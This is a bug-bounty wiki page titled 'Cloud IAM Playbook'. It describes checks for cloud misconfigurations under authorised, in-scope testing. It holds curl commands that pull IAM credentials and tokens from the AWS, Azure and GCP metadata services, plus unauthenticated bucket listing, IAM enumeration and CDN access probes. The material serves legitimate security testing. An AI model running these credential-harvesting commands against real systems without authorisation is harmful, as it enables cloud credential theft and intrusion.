---
title: Cloud IAM Playbook
category: exploitation
tags:
- cloud
- iam
- azure
- aws
- metadata
order: 35
---

# Cloud IAM Playbook

Purpose: Operational checks for cloud identity and access misconfigurations that appear in 2025–2026 bug-bounty programs (Azure, AWS, GCP). Focus on metadata endpoints, over-privileged roles, and public storage. Always confirm scope and ownership before any request.

## Workflow

### Metadata and Instance Identity (AWS / Azure / GCP)

```bash
# AWS IMDSv1 (only if SSRF or local confirmed and in scope)
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Azure IMDS
curl -s -H "Metadata:true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

# GCP
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
```

Why it works: Many SSRF or SSRF-like findings still reach the link-local metadata service when the instance has not enforced IMDSv2 or equivalent. When to use: After a confirmed SSRF to an internal host, or when testing a known cloud-hosted origin IP that is in scope.

### Public Storage and Role Enumeration

```bash
# AWS S3 unauthenticated list (scope-checked bucket name)
aws s3 ls s3://example-bucket --no-sign-request

# Azure blob
az storage blob list --account-name exampleacct --container-name public --auth-mode login

# GCP
gsutil ls gs://example-bucket
```

### IAM Policy Review (when credentials are obtained via legitimate PoC)

```bash
# AWS
aws iam get-user
aws iam list-attached-user-policies --user-name $(aws sts get-caller-identity --query Arn --output text | cut -d/ -f2)

# Azure
az role assignment list --assignee $(az account show --query user.name -o tsv)
```


## AWS re:Invent 2026 Agent Controls and IMDSv2 Notes (additive)

AWS re:Invent 2026 (November 2026) introduced preview services for agent identity (IAM for agents), credential brokering, and automated reasoning guardrails (Greenlight). When a target uses these, treat each agent as a distinct principal with its own role; shared roles across agents are a finding.

IMDSv2 remains the primary control against metadata SSRF. Confirm hop limit and token requirement:

```bash
# From inside an instance (only if in scope and authorized)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Why it works: many fleets still allow IMDSv1 or hop limits >1, enabling SSRF-to-credential chains. When to use: after confirming an SSRF or shell on a cloud workload and verifying the program permits metadata access.

Sources:
- https://builder.aws.com/content/3MuQvNJy9go55leywscapLBYl07/securing-ai-agents-on-aws-what-reinvent-changed-and-how-to-use-it
- https://techearl.com/cloud-metadata-ssrf

Related: [[AI-Agentic-Workflows|agentic workflows]], [[AI-Chatbot-And-LLM-Surface|AI chatbot surface]]

## Pitfalls

- Metadata access without a prior in-scope SSRF or local foothold is out of scope on most programs.
- Microsoft’s November 2026 Identity and Azure bounty revisions organize awards by root cause (code injection, authentication issues, SSRF, information disclosure) and cap selected critical Identity findings at $100k; always read the current MSRC tables.
- Highly privileged admin actions that an administrator is already allowed to perform are typically excluded.
- Do not exfiltrate real customer data; stop at the minimal proof that a role or key is usable.

## Sources

- https://raw.githubusercontent.com/su6osec/Bug-Bounty-Hunting-Methodology-2026/main/README.md (cloud sections)
- https://cybersecuritynews.com/microsoft-revamps-entra-id-bug-bounty/ (2026-12-01)
- https://github.com/su6osec/Bug-Bounty-Hunting-Methodology-2026

Related: [[Recon-Methodology|recon pipeline]], [[AI-Agentic-Workflows|agentic workflows]], [[Tooling-2026|tooling]], [[Access-Control-Playbook|access control]]

## Google Cloud Root-in-Cloud $250k Tier (additive 2026)

Google Cloud VRP introduced a $250,000 “Root-in-Cloud” tier (announced October 2026) for research that demonstrates full administrative control (roles/owner or equivalent IAM control) over arbitrary projects or organizations with no prior access, no leaked credentials, and no user interaction. Proof is performed against a designated service account rather than live customer projects.

Why it works: the program explicitly rewards architectural tenant-isolation bypasses that automated scanning rarely finds. When to use: only on programs that list the Google Cloud VRP and after confirming the exact proof-of-root criteria on the current MSRC/Google page.

Sources:
- https://cloud.google.com/blog/products/identity-security/cloud-ciso-perspectives-introducing-new-tier-for-google-cloud-vrp/
- https://gbhackers.com/google-offers-250000-bug-bounty/

Related: [[AI-Agent-Exposure-Playbook|AI agent exposure]]

## CDN Media URL Authentication Gaps (additive 2026)

Public write-ups from December 2026 note that CDN-hosted media URLs (e.g., `/service_FR_01-01-2025_12-00-00.mp4`) sometimes lack authentication even when the application itself requires login. A simple HEAD or GET against the direct media path can return 200 with the content if the CDN does not enforce signed URLs or origin access controls.

```bash
# Scope-checked example: test a discovered media path
curl -sI "https://cdn.target.example/media/private-video.mp4" | head -n 5
# Look for 200 OK without auth cookies/headers
```

Why it works: media assets are frequently uploaded to a public or weakly protected CDN bucket or distribution while the app UI gates access. When to use: after discovering media URLs via JS, HAR, or recon, and confirming the asset is in scope.

Sources:
- https://bugbountytips.org/ (CDN media URL tip, 13 Dec 2026)

Related: [[Access-Control-Playbook|access control]], [[Dorking-Arsenal|dorking]]

## pathbreak-audit for AWS IAM Escalation Paths (additive 2026-12-31)

pathbreak-audit is an open-source CLI that scans AWS IAM policies for roles and users whose permissions can escalate to administrator. It ranks self-granting actions (iam:AttachRolePolicy, etc.) above pure lateral movement and flags toxic combinations such as iam:PassRole + lambda:CreateFunction.

```bash
# After obtaining scoped credentials via legitimate PoC
pathbreak-audit --profile target-role
# Reviews direct findings and toxic combinations; data-access checks off by default
```

Why it works: many cloud programs still expose over-privileged roles or missing SCPs; the tool surfaces concrete escalation paths from a starting principal. When to use: after you have a low-privilege credential in scope and need to map privilege-escalation potential without broad scanning.

Sources:
- https://4sysops.com/archives/pathbreak-audit-finds-aws-iam-roles-that-can-escalate-to-admin/

Related: [[Access-Control-Playbook|access control]]

<!-- backlinks:auto-start -->

## Backlinks

- [[access-control-playbook\|Access Control Playbook]]
- [[ai-agent-exposure-playbook\|AI Agent Exposure Playbook]]
- [[ai-agentic-workflows\|AI Agentic Workflows]]
- [[dorking-arsenal\|Dorking Arsenal]]
- [[learning-path\|Learning Path]]
- [[mcp-security\|MCP Security]]
- [[recon-methodology\|Recon Methodology]]
- [[tooling-2026\|Tooling 2026]]

<!-- backlinks:auto-end -->
